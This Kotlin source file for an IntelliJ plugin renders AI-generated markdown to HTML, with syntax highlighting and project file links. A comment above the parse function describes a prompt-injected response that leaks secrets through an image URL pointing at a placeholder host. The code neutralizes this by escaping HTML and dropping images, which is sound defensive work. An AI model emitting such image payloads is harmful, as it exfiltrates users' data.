package com.uibuilder.claudecodeui.ui

import com.intellij.lang.Language
import com.intellij.openapi.application.ApplicationManager
import com.intellij.openapi.util.Computable
import com.intellij.openapi.editor.richcopy.HtmlSyntaxInfoUtil
import com.intellij.openapi.fileEditor.OpenFileDescriptor
import com.intellij.openapi.fileTypes.FileTypeManager
import com.intellij.openapi.fileTypes.LanguageFileType
import com.intellij.openapi.project.Project
import com.intellij.openapi.util.text.StringUtil
import com.intellij.openapi.vfs.LocalFileSystem
import org.intellij.markdown.MarkdownElementTypes
import org.intellij.markdown.MarkdownTokenTypes
import org.intellij.markdown.ast.ASTNode
import org.intellij.markdown.flavours.gfm.GFMFlavourDescriptor
import org.intellij.markdown.html.HtmlGenerator
import org.intellij.markdown.parser.CancellationToken
import org.intellij.markdown.parser.MarkdownParser
import java.nio.file.Files
import java.nio.file.Path

/** Splits markdown into prose and fenced code blocks so code can be rendered with highlighting and a Copy button. */
object MarkdownSegments {
    sealed interface Segment {
        data class Text(val markdown: String) : Segment
        data class Code(val language: String, val code: String, val closed: Boolean) : Segment
    }

    private val OPEN = Regex("^ {0,3}(`{3,}|~{3,})\\s*([^`\\s]*)[^`]*$")

    fun split(markdown: String): List<Segment> {
        val segments = mutableListOf<Segment>()
        val text = StringBuilder()
        val code = StringBuilder()
        var fence: String? = null
        var language = ""

        fun flushText() {
            val value = text.toString().trim('\n')
            if (value.isNotBlank()) segments += Segment.Text(value)
            text.setLength(0)
        }

        for (line in markdown.split('\n')) {
            val open = fence
            if (open == null) {
                val match = OPEN.matchEntire(line)
                if (match != null) {
                    flushText()
                    fence = match.groupValues[1]
                    language = match.groupValues[2]
                    code.setLength(0)
                } else {
                    text.append(line).append('\n')
                }
            } else {
                val trimmed = line.trim()
                if (trimmed.length >= open.length && trimmed.all { it == open[0] }) {
                    segments += Segment.Code(language, code.toString().trimEnd('\n'), closed = true)
                    fence = null
                } else {
                    code.append(line).append('\n')
                }
            }
        }
        if (fence != null) segments += Segment.Code(language, code.toString().trimEnd('\n'), closed = false)
        else flushText()
        return segments
    }
}

/** Converts prose markdown (GFM) to HTML for [WrappingHtmlPane], turning project file references into links. */
class MarkdownHtmlRenderer(private val files: FileReferenceResolver?) {
    private val flavour = GFMFlavourDescriptor()

    fun toHtml(markdown: String): String {
        val safe = neutralizeActiveContent(markdown)
        val tree = parse(safe)
        var html = HtmlGenerator(safe, tree, flavour).generateHtml()
            .removePrefix("<body>").removeSuffix("</body>")
        html = IMG_TAG.replace(html, "")
        if (files != null) {
            html = INLINE_CODE.replace(html) { match ->
                val raw = StringUtil.unescapeXmlEntities(match.groupValues[1])
                val target = files.linkFor(raw)
                if (target != null) "<a href=\"$target\">${match.value}</a>" else match.value
            }
        }
        return html
    }

    /**
     * Swing's HTML renderer fetches images, stylesheets and backgrounds as soon as it displays them, so a
     * prompt-injected response could exfiltrate data (e.g. `![](https://host/?q=<secret>)`) without any user action.
     * Raw HTML is therefore shown as literal text and images are turned into ordinary links.
     */
    private fun parse(markdown: String): ASTNode =
        MarkdownParser(flavour, false, CancellationToken.NonCancellable).buildMarkdownTreeFromString(markdown as CharSequence)

    private fun neutralizeActiveContent(markdown: String): String {
        val tree = parse(markdown)
        val escapeLt = BooleanArray(markdown.length)
        val dropped = BooleanArray(markdown.length)
        var changed = false
        fun visit(node: ASTNode) {
            when (node.type) {
                // Code is already rendered as escaped text; escaping again would show "&lt;" literally.
                MarkdownElementTypes.CODE_SPAN, MarkdownElementTypes.CODE_BLOCK, MarkdownElementTypes.CODE_FENCE -> return
                MarkdownElementTypes.HTML_BLOCK, MarkdownTokenTypes.HTML_TAG, MarkdownTokenTypes.HTML_BLOCK_CONTENT -> {
                    for (i in node.startOffset until node.endOffset) if (markdown[i] == '<') { escapeLt[i] = true; changed = true }
                    return
                }
                MarkdownElementTypes.IMAGE -> if (markdown.getOrNull(node.startOffset) == '!') {
                    dropped[node.startOffset] = true
                    changed = true
                }
            }
            node.children.forEach(::visit)
        }
        visit(tree)
        if (!changed) return markdown
        return buildString(markdown.length + 16) {
            markdown.forEachIndexed { i, c ->
                when {
                    dropped[i] -> Unit
                    escapeLt[i] -> append("&lt;")
                    else -> append(c)
                }
            }
        }
    }

    companion object {
        private val INLINE_CODE = Regex("(?<!<pre>)<code>([^<]{1,300})</code>")
        private val IMG_TAG = Regex("<img\\b[^>]*>", RegexOption.IGNORE_CASE)
    }
}

/** Resolves `path/to/File.kt:42`-style references to project files, producing `claude-file:` links. */
class FileReferenceResolver(private val project: Project) {
    private val cache = HashMap<String, String?>()
    private val base: Path? = project.basePath?.let { Path.of(it) }

    fun linkFor(reference: String): String? = cache.getOrPut(reference) {
        val match = REFERENCE.matchEntire(reference.trim()) ?: return@getOrPut null
        val root = base ?: return@getOrPut null
        val path = runCatching { root.resolve(match.groupValues[1]).normalize() }.getOrNull() ?: return@getOrPut null
        if (!path.startsWith(root) || !Files.isRegularFile(path)) return@getOrPut null
        val line = match.groupValues[2].toIntOrNull() ?: 0
        "$SCHEME${root.relativize(path).toString().replace('\\', '/')}#$line"
    }

    /** Opens the file for a `claude-file:` link. Returns false for other links. */
    fun open(link: String): Boolean {
        if (!link.startsWith(SCHEME)) return false
        val root = base ?: return true
        val rel = link.removePrefix(SCHEME).substringBefore('#')
        val line = link.substringAfter('#', "0").toIntOrNull() ?: 0
        val vFile = LocalFileSystem.getInstance().refreshAndFindFileByNioFile(root.resolve(rel)) ?: return true
        OpenFileDescriptor(project, vFile, (line - 1).coerceAtLeast(0), 0).navigate(true)
        return true
    }

    companion object {
        const val SCHEME = "claude-file:"
        private val REFERENCE = Regex("^\\.?/?([\\w.@\\-]+(?:/[\\w.@\\-]+)*\\.[A-Za-z0-9]+)(?::(\\d+)(?:[-:]\\d+)?)?$")
    }
}

/** Lexer-based syntax highlighting using the IDE's current colour scheme. */
object CodeHighlighter {
    private val ALIASES = mapOf(
        "kotlin" to "kt", "java" to "java", "python" to "py", "py" to "py", "javascript" to "js", "js" to "js",
        "typescript" to "ts", "ts" to "ts", "tsx" to "tsx", "jsx" to "jsx", "json" to "json", "jsonc" to "json",
        "xml" to "xml", "html" to "html", "css" to "css", "scss" to "scss", "yaml" to "yaml", "yml" to "yml",
        "bash" to "sh", "sh" to "sh", "shell" to "sh", "zsh" to "sh", "console" to "sh", "shellscript" to "sh",
        "sql" to "sql", "go" to "go", "golang" to "go", "rust" to "rs", "c" to "c", "cpp" to "cpp", "c++" to "cpp",
        "csharp" to "cs", "c#" to "cs", "ruby" to "rb", "php" to "php", "swift" to "swift", "groovy" to "groovy",
        "gradle" to "gradle", "toml" to "toml", "markdown" to "md", "properties" to "properties", "scala" to "scala",
        "dart" to "dart", "lua" to "lua", "vue" to "vue", "ini" to "ini", "diff" to "diff", "patch" to "patch",
        "powershell" to "ps1", "dockerfile" to "dockerfile", "objective-c" to "m", "proto" to "proto", "graphql" to "graphql",
    )

    fun resolveLanguage(hint: String): Language? {
        val key = hint.trim().lowercase()
        if (key.isEmpty() || key == "text" || key == "plaintext" || key == "txt") return null
        val manager = FileTypeManager.getInstance()
        val ext = ALIASES[key] ?: key
        val fileType = if (ext == "dockerfile") manager.getFileTypeByFileName("Dockerfile") else manager.getFileTypeByExtension(ext)
        (fileType as? LanguageFileType)?.language?.let { return it }
        return Language.getRegisteredLanguages().firstOrNull { it.id.equals(hint, true) || it.displayName.equals(hint, true) }
    }

    /** Returns HTML (without wrapping `<pre>`) for [code]; falls back to escaped plain text. */
    fun highlight(project: Project, languageHint: String, code: String): String {
        val language = runCatching { resolveLanguage(languageHint) }.getOrNull()
        if (language != null && code.length < 200_000) {
            val html = runCatching {
                ApplicationManager.getApplication().runReadAction(Computable {
                    StringBuilder().also {
                        HtmlSyntaxInfoUtil.appendHighlightedByLexerAndEncodedAsHtmlCodeSnippet(it, project, language, code, 1f)
                    }.toString()
                })
            }.getOrNull()
            if (!html.isNullOrEmpty()) return html
        }
        return StringUtil.escapeXmlEntities(code)
    }
}
